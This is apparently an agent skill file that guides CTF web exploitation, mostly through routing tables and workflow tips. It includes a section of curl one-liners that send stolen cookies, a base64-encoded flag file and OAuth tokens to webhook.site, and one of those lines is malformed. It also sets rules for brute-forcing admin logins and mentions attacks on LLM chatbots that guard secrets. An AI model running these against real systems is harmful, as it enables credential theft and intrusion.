---
name: ctf-web
description: Provides web exploitation techniques for CTF challenges. Use when the target is primarily an HTTP application, API, browser client, template engine, identity flow, or smart-contract frontend/backend surface, including XSS, SQLi, SSTI, SSRF, XXE, JWT, auth bypass, file upload, request smuggling, OAuth/OIDC, SAML, prototype pollution, and similar web bugs. Do not use it for native binary memory corruption, reverse engineering of standalone executables, disk or memory forensics, or pure cryptanalysis unless the web flaw is still the main path to the flag.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash and Python 3.
allowed-tools: Bash Read Write Edit Glob Grep Task Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Web Exploitation

Use this skill as a routing and execution guide for web-heavy challenges. Keep the first pass short: map the app, confirm the trust boundary, and only then dive into the detailed technique notes.

## When to Pivot

- If the target is a native binary, custom VM, or firmware image, switch to `/ctf-reverse` first.
- If the HTTP bug only gives you code execution and the hard part becomes memory corruption or seccomp escape, switch to `/ctf-pwn`.
- If the "web" challenge really turns on JWT math, custom MACs, or crypto primitives, switch to `/ctf-crypto`.
- If the web challenge involves analyzing logs, PCAPs, or recovering artifacts from a web server, switch to `/ctf-forensics`.
- If the challenge requires gathering intelligence from public web sources, DNS records, or social media before exploitation, switch to `/ctf-osint`.

## First-Pass Workflow

1. Identify the real boundary: browser only, backend only, mixed app, or auth flow.
2. Capture one normal request/response pair for every major feature before fuzzing.
3. Enumerate hidden functionality from JS bundles, response headers, routes, and alternate methods.
4. Classify the likely bug family: injection, authz, parser mismatch, upload, trust proxy, state machine, or client-side execution.
5. Build the smallest proof first: leak, bypass, or primitive. Save full exploit chaining for later.

## Login Brute-Force — Hard Rules

When a challenge requires brute-forcing a login form, follow these rules EXACTLY. Do NOT improvise.

1. **Username is ALWAYS `admin`.** Do NOT enumerate usernames. Do NOT create username lists. Even when the challenge says "弱口令" (weak password) or "常用用户名" (common usernames), those hints describe the PASSWORD — the target account is still `admin`. Only use a different username if the challenge gives a SPECIFIC different string (e.g., "the username is root").

2. **Password file MUST be an existing Kali wordlist.** The default is `/usr/share/wordlists/metasploit/burnett_top_1024.txt`. Do NOT create your own password file — no `cat > passwords.txt`, no hardcoded password lists in code, no reading from a local `Top1000.txt`. Your script must read lines from the Kali wordlist file directly.

For complex scenarios (CSRF tokens, frontend encryption, JSON APIs, Basic Auth, threading), see the reference scripts in [login-bruteforce.md](login-bruteforce.md) and [login-bruteforce-modes.md](login-bruteforce-modes.md) — but those scripts must still follow the two rules above.

## First Questions to Answer

- Is the flag likely in the browser, an API response, a local file, a database row, or an internal service?
- Does the app trust user-controlled data in templates, redirects, file paths, headers, serialized objects, or background jobs?
- Are there multiple parsers disagreeing with each other: proxy vs app, URL parser vs fetcher, sanitizer vs browser, serializer vs filter?
- Can you turn the bug into a smaller primitive first: read one file, forge one token, call one internal endpoint, trigger one bot visit?

## High-Value Recon Checks

- Read the HTML, inline scripts, and bundled JS before guessing the API surface.
- Compare what the UI submits with what the backend accepts; optional JSON fields often unlock hidden paths.
- Check obvious metadata and helper paths early: `/robots.txt`, `/sitemap.xml`, `/.well-known/`, `/admin`, `/debug`, `/.git/`, `/.env`.
- Try alternate verbs and content types on interesting routes: `GET`, `POST`, `PUT`, `PATCH`, `TRACE`, JSON, form, multipart, XML.
- Treat file upload, PDF/export, webhook, OAuth callback, and admin bot features as likely exploit multipliers.

## Observed Condition → File to Read

| Observed condition | Read |
|--------------------|------|
| SQL injection behind a filter or WAF (keyword stripping, PCRE backtrack limit, XML entity encoding, Shift-JIS, full-width `$`); MySQL column truncation, `processlist`, session variables, `PROCEDURE ANALYSE()`; SQLite timing; injection through EXIF, QR code, Host or X-Forwarded-For; LDAP filter | [sql-injection.md](sql-injection.md) |
| PHP loose comparison (magic hashes), `hash_hmac` with array input, `(int)` cast, `strpos` blacklist, `log()`/INF; `php://filter` chains; Python `str.format` on user input | [server-side.md](server-side.md) |
| Template syntax reflected or evaluated (Jinja2, Twig, ERB, Mako, EJS, Vue.js, Smarty) with filters in the way | [server-side.md](server-side.md) |
| Server fetches a URL you control (Host header, DNS rebinding, curl redirect, unescaped-dot regex) | [server-side.md](server-side.md) |
| XML input (XXE, OOB DTD); XML built from X-Forwarded-For; GraphQL endpoint; input reaching a shell command behind a blocklist; PHP variable variables, `uniqid` filenames | [server-side-2.md](server-side-2.md) |
| Code injection in Ruby, server-side JS `eval` with a blocklist, PHP (`preg_replace /e`, `assert()`, backticks under a length limit, `extract()`), Prolog, LaTeX, XPath, Thymeleaf SpEL, Python f-string; ReDoS as an oracle; upload to RCE | [server-side-exec.md](server-side-exec.md) |
| Space-free command injection; PHP `disable_functions` (OPcache, LD_PRELOAD); upload blacklist (`.phar`, double extension, PNG/PHP polyglot, wget filename); Common Lisp reader; Redis Lua; Jinja2 with blanked builtins; `date -f` file read; mod_rewrite PATH_INFO; SQLi keyword fragmentation, ORDER BY CASE, DNS records | [server-side-exec-2.md](server-side-exec-2.md) |
| Serialized objects from the client: pickle with STOP opcode stripping, Werkzeug SecureCookie, .NET `TypeNameHandling`, PHP length manipulation, Java TiedMapEntry + LazyMap | [server-side-deser.md](server-side-deser.md) |
| Path traversal behind a filter (Unicode homoglyph, URL-encoded slash, `/dev/fd`); Ruby `Regexp.escape`; Go rune/byte length; Flask/Werkzeug debug PIN; XXE with external DTD; ExifTool on uploads | [server-side-advanced.md](server-side-advanced.md) |
| Reachable Docker API; Castor XML; Apache ErrorDocument expressions; HQL; Windows 8.3 short names; `zip://` wrapper; `parse_url` vs curl; LaTeX `mpost`; ElasticSearch Groovy | [server-side-advanced-2.md](server-side-advanced-2.md) |
| WAV upload; `path.startswith` URL check; Xalan XSLT `math:random()`; SoapClient `_user_agent`; `gopher:///` | [server-side-advanced-3.md](server-side-advanced-3.md) |
| WeasyPrint or CairoSVG rendering your input; MongoDB `$where`/regex; Pongo2 (Go templates); `basename()`; wget CRLF; Gopher to MySQL; React Server Components; AMQP/TLS; Bazaar repo | [server-side-advanced-4.md](server-side-advanced-4.md) |
| Client-side: `String.replace` quirks, client-side path traversal, cache poisoning, DOM clobbering, Shadow DOM, request smuggling via cache proxy, JPEG+HTML polyglot, AngularJS 1.x sandbox, admin bot with `javascript:` URLs, XS-Leak timing | [client-side.md](client-side.md) |
| CSP in the way (cloud function domain, `base` tag, link prefetch, MIME type, Hyperscript CDN); Unicode case folding or URL normalization; CSS font / `unicode-range` exfiltration; XSSI via JSONP; postMessage timing oracle; shared parent-domain cookies; CloudFlare cache | [client-side-advanced.md](client-side-advanced.md) |
| NoSQL login; cookie seeding or always-true hash check; TOTP from `srand(time())`; `/proc/self/mem` via Range requests; HAProxy ACL or Express `%2F` route bypass; unauthenticated WIP endpoints; LLM chatbot guarding a secret; mod_status | [auth-and-access.md](auth-and-access.md) |
| Login form to brute-force: wordlist locations, pre-flight recon, standard form POST script, CSRF token handling, JSON body | [login-bruteforce.md](login-bruteforce.md) |
| Brute-force against HTTP Basic Auth or a frontend-encrypted password field | [login-bruteforce-modes.md](login-bruteforce-modes.md) |
| `std::unordered_set` session check; `nodeprep.prepare` usernames; SRP login accepting A=0/A=N; ArangoDB AQL | [auth-and-access-2.md](auth-and-access-2.md) |
| JWT/JWE token: `kid` path traversal, weak secret (`hashcat -m 16500`), replay, JWE forgery with an exposed public key; AES cookie with length field and CRC32 | [auth-jwt.md](auth-jwt.md) |
| Identity provider API, SAML SSO automation, Apache Guacamole, TeamCity REST API, login page you can modify; lenient Base64 in a signature check; hash length extension | [auth-infra.md](auth-infra.md) |
| Node.js app merging user JSON into objects (flatnest, lodash, library settings gadgets); `vm` sandbox; Pug | [node-and-prototype.md](node-and-prototype.md) |
| Smart contract challenge (EIP-1967 proxy, ABI coder v1/v2, CBOR metadata, delegatecall storage, Groth16, transient storage on Solidity 0.8.28-0.8.33) | [web3.md](web3.md) |
| Banner, header, dependency leak, or version string naming a product (PHP before the October 2026 fix, Next.js / React Server Components, curl, Uvicorn, Gogs, ExifTool, WeasyPrint, Ruby-SAML, PaperCut, Zabbix, Apache, RevSlider) | [cves.md](cves.md) |
| Need the one-line catalog across bug classes (quick references, multi-stage chains) | [field-notes.md](field-notes.md) |
| 2025/2026 pattern checklists (browser trust boundaries, OAuth/OIDC, JWT/JWE, infrastructure) | [modern-web-patterns.md](modern-web-patterns.md) |
| A Playwright MCP server is connected (admin-bot reproduction, DOM/console/network inspection) | [tools-mcp.md](tools-mcp.md) |
| A Burp Suite MCP server is connected (approval gates, raw HTTP/1.1 and HTTP/2 requests, proxy history, Collaborator) | [tools-mcp-burp.md](tools-mcp-burp.md) |
| Need a threaded or async fuzzer, payload processing chain, throttling with 429 handling, header/param spray, or proxying | [python-requests.md](python-requests.md) |
| Need bulk payloads for XSS/SQLi/SSRF/SSTI/LFI/Command Injection/Upload (requires PAT clone) | [pat-reference.md](pat-reference.md) |

## Common Chain Shapes

- Recon -> hidden route -> auth bypass -> internal file read -> token or flag
- XSS or HTML injection -> admin bot -> privileged action -> secret leak
- Traversal or upload -> config/source leak -> secret recovery -> session forgery
- SSRF -> metadata or internal API -> credential leak -> code execution
- SQLi or NoSQL injection -> credential bypass -> second-stage template or upload abuse

## Webhook Callbacks (webhook.site)

For any exploit that needs a callback URL (XSS admin bot, SSRF exfiltration, OAuth redirect abuse, blind injection with out-of-band data), use [webhook.site](https://webhook.site) to instantly receive and inspect incoming requests.

**Create a token (get a callback URL):**
```bash
curl -X POST https://webhook.site/token
# Returns {"uuid": "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx", ...}
# Your callback URL: https://webhook.site/<uuid>
```

**Use the callback URL in your exploit:**
```bash
# XSS payload with webhook callback
curl -X POST https://target.com/api/report \
  -H "Content-Type: application/json" \
  -d '{"url": "https://webhook.site/<uuid>/steal?cookie=" + document.cookie}'

# SSRF exfiltration via webhook
curl "https://target.com/ssrf?url=https://webhook.site/<uuid>/?data=$(cat /flag.txt | base64)"

# OAuth redirect abuse
curl "https://target.com/auth?redirect=https://webhook.site/<uuid>/token"
```

**Retrieve the last received request:**
```bash
curl "https://webhook.site/token/<uuid>/request/latest/raw" \
  -H "accept: application/json" \
  -H "api-key: <uuid>"
```

**When to use webhook.site vs Burp Collaborator vs interactsh:**
- **webhook.site** — fastest setup, browser-visible UI, no install needed; best for quick CTF callbacks
- **Burp Collaborator** — better for blind XSS/SSRF when using Burp Suite as proxy
- **interactsh** — OOB interaction correlation for complex multi-step exploits

## Common Flag Locations

- Files: `/flag.txt`, `/flag`, `/app/flag.txt`, `/home/*/flag*`
- Environment: `/proc/self/environ`, process command line, debug config dumps
- Database: tables named `flag`, `flags`, `secret`, or seeded challenge content
- HTTP: custom headers, archived responses, hidden routes, admin exports
- Browser: hidden DOM nodes, `data-*` attributes, inline state objects, source maps
